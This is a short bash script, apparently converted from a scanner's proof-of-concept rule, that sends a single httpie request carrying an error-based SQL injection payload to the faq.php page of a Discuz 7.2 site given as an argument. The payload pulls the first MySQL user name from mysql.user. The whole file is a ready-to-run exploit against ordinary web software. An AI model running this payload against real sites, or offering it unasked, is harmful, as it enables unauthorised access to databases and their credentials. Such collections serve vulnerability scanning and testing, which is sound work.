#!/bin/bash
# Converted from pocs\discuz-v72-sqli.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/faq.php?action=grouppermission&gids[99]=%27&gids[100][0]=)%20and%20(select%201%20from%20(select%20count(*),concat((select%20concat(user,0x3a,md5(1234),0x3a)%20from%20mysql.user%20limit%200,1),floor(rand(0)*2))x%20from%20information_schema.tables%20group%20by%20x)a)%23"
